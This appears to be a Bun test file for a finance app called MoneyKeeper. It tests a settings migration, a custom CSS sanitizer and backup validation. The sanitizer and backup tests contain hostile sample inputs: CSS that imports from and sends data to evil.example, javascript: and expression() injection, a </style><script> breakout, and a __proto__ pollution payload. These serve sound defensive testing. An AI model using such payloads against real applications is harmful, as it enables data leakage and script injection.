import { describe, expect, test } from "bun:test";
import {
  createBackupPayload,
  parseAndValidateBackup,
  serializeBackupJson,
  summarizeBackupCounts,
} from "../src/core/backup";
import { sanitizeCustomCss } from "../src/core/cssSanitizer";
import {
  createDefaultAccounts,
  createDefaultAppSettings,
  createDefaultCategories,
  createDefaultCustomPages,
  createDefaultDashboardWidgets,
  normalizeMenuLayoutConfig,
  upgradeAppSettingsV1ToV2,
} from "../src/core/db";
import { DEFAULT_PIN_ITERATIONS, DEFAULT_THEME_COLOR } from "../src/core/types";

const NOW = "2026-12-07T10:00:00.000Z";

describe("db: Dexie v1 -> v2 マイグレーション互換", () => {
  test("v1 の AppSettings レコードを既存値無破壊で v2 へアップグレードする", () => {
    const v1Settings = {
      id: "default" as const,
      themeColor: "#1e50a2",
      themeMode: "dark" as const,
      reducedMotion: "on" as const,
      dashboardOrder: ["recent", "balances", "summary", "categories"],
      updatedAt: "2026-04-01T00:00:00.000Z",
    };

    const migrated = upgradeAppSettingsV1ToV2(v1Settings, NOW);

    expect(migrated.themeColor).toBe("#1e50a2");
    expect(migrated.themeMode).toBe("dark");
    expect(migrated.reducedMotion).toBe("on");
    expect(migrated.dashboardOrder).toEqual([
      "recent",
      "balances",
      "summary",
      "categories",
    ]);
    expect(migrated.customCss).toBe("");
    expect(migrated.menuLayout.items.length).toBeGreaterThanOrEqual(7);
    expect(migrated.menuLayout.lockMenuEditingWithPin).toBe(false);
    expect(migrated.updatedAt).toBe("2026-04-01T00:00:00.000Z");

    const widgets = createDefaultDashboardWidgets(migrated.dashboardOrder);
    expect(widgets.map((w) => w.id)).toEqual([
      "recent",
      "balances",
      "summary",
      "categories",
    ]);
  });

  test("欠落したメニュー項目がある場合でも既存順序を維持して補完する", () => {
    const normalized = normalizeMenuLayoutConfig({
      lockMenuEditingWithPin: true,
      items: [
        {
          id: "settings",
          path: "settings",
          label: "環境設定",
          icon: "tune",
          showInAppBar: true,
          showInTabBar: false,
          showInDrawer: true,
          sortOrder: 0,
        },
      ],
    });

    expect(normalized.lockMenuEditingWithPin).toBe(true);
    expect(normalized.items[0]?.id).toBe("settings");
    expect(normalized.items[0]?.label).toBe("環境設定");
    expect(normalized.items.some((item) => item.id === "timeline")).toBe(true);
    expect(normalized.items.some((item) => item.id === "accounts")).toBe(true);
  });
});

describe("cssSanitizer: カスタム CSS の安全性検証", () => {
  test("安全な CSS 記述はそのまま維持する", () => {
    const safe = `
      .app-toolbar { border-radius: 1.5rem; }
      body { --primary: #3b7960; }
    `;
    const result = sanitizeCustomCss(safe);
    expect(result.removedCount).toBe(0);
    expect(result.css).toContain(".app-toolbar");
    expect(result.css).toContain("--primary: #3b7960");
  });

  test("@import / javascript: / expression( / </style> / 外部 url() を無害化する", () => {
    const malicious = `
      @import url("https://evil.example/leak.css");
      .box {
        background: url("https://evil.example/track?secret=1");
        width: expression(alert(1));
        color: red;
        -moz-binding: url("javascript:alert(1)");
      }
      @im/*hide*/port "https://evil.example/2.css";
      a { content: "ja/*x*/vascript:alert(1)"; }
      </style><script>alert(1)</script>
    `;
    const result = sanitizeCustomCss(malicious);

    expect(result.removedCount).toBeGreaterThan(0);
    expect(result.css.toLowerCase()).not.toContain("@import");
    expect(result.css.toLowerCase()).not.toContain("expression(");
    expect(result.css.toLowerCase()).not.toContain("javascript:");
    expect(result.css.toLowerCase()).not.toContain("</style");
    expect(result.css.toLowerCase()).not.toContain("<script");
    expect(result.css).not.toContain("https://evil.example");
    expect(result.css).toContain("color: red");
  });
});

describe("backup: JSON エクスポート・バリデーション・v1 互換", () => {
  test("全テーブルをシリアライズして再パースできる", () => {
    const accounts = createDefaultAccounts(NOW);
    const categories = createDefaultCategories();
    const settings = createDefaultAppSettings(NOW);
    settings.pinHash = "dGVzdGhhc2g=";
    settings.pinSalt = "dGVzdHNhbHQ=";
    settings.pinIterations = DEFAULT_PIN_ITERATIONS;
    settings.customCss = ".card { padding: 1rem; }";

    const json = serializeBackupJson(
      {
        accounts,
        categories,
        rawEvents: [
          {
            id: "raw-1",
            source: "manual",
            importedAt: NOW,
            occurredDate: "2026-12-07",
            amount: -1200,
            description: "ランチ",
            payee: "定食屋",
            accountId: accounts[0].id,
            payload: { type: "expense" },
          },
        ],
        transactions: [
          {
            id: "tx-1",
            date: "2026-12-07",
            type: "expense",
            amount: 1200,
            accountId: accounts[0].id,
            categoryId: categories[0].id,
            payee: "定食屋",
            description: "ランチ",
            rawEventIds: ["raw-1"],
            createdAt: NOW,
            updatedAt: NOW,
          },
        ],
        budgets: [{ id: "b-1", limitAmount: 50_000 }],
        appSettings: [settings],
        dashboardWidgets: createDefaultDashboardWidgets(),
        customPages: createDefaultCustomPages(NOW),
      },
      NOW,
    );

    const parsed = parseAndValidateBackup(json);
    const counts = summarizeBackupCounts(parsed);

    expect(parsed.schemaVersion).toBe(2);
    expect(counts.accounts).toBe(4);
    expect(counts.transactions).toBe(1);
    expect(counts.customPages).toBe(1);
    expect(parsed.data.appSettings[0]?.pinIterations).toBe(
      DEFAULT_PIN_ITERATIONS,
    );
    expect(parsed.data.appSettings[0]?.customCss).toBe(
      ".card { padding: 1rem; }",
    );
  });

  test("バックアップ復元時に悪意ある customCss を自動サニタイズし、v1 形式も受け入れる", () => {
    const v1Payload = {
      schemaVersion: 1,
      appName: "MoneyKeeper",
      exportedAt: NOW,
      data: {
        accounts: createDefaultAccounts(NOW),
        categories: createDefaultCategories(),
        rawEvents: [],
        transactions: [],
        appSettings: [
          {
            id: "default",
            themeColor: DEFAULT_THEME_COLOR,
            themeMode: "auto",
            reducedMotion: "auto",
            dashboardOrder: ["summary", "recent"],
            customCss: '@import "https://evil.test"; body { opacity: 0.9; }',
          },
        ],
      },
    };

    const parsed = parseAndValidateBackup(JSON.stringify(v1Payload));
    expect(parsed.schemaVersion).toBe(2);
    expect(parsed.data.appSettings[0]?.customCss).not.toContain("@import");
    expect(parsed.data.appSettings[0]?.customCss).toContain("opacity: 0.9");
    expect(parsed.data.dashboardWidgets.length).toBe(4);
  });

  test("破損 JSON・未知スキーマ・不正レコード・プロトタイプ汚染を拒否する", () => {
    expect(() => parseAndValidateBackup("")).toThrow();
    expect(() => parseAndValidateBackup("{invalid")).toThrow();

    const futureBackup = createBackupPayload({
      accounts: [],
      categories: [],
      rawEvents: [],
      transactions: [],
      budgets: [],
      appSettings: [],
      dashboardWidgets: [],
      customPages: [],
    });
    const badVersionJson = JSON.stringify({
      ...futureBackup,
      schemaVersion: 999,
    });
    expect(() => parseAndValidateBackup(badVersionJson)).toThrow();

    const badTxJson = JSON.stringify({
      schemaVersion: 2,
      appName: "MoneyKeeper",
      data: {
        accounts: [],
        categories: [],
        rawEvents: [],
        transactions: [{ id: "t1", date: "not-a-date", type: "expense" }],
      },
    });
    expect(() => parseAndValidateBackup(badTxJson)).toThrow();

    const protoPollutedJson =
      '{"schemaVersion":2,"appName":"MoneyKeeper","data":{"__proto__":{"polluted":true},"accounts":[],"categories":[],"rawEvents":[],"transactions":[]}}';
    expect(() => parseAndValidateBackup(protoPollutedJson)).toThrow();
  });
});
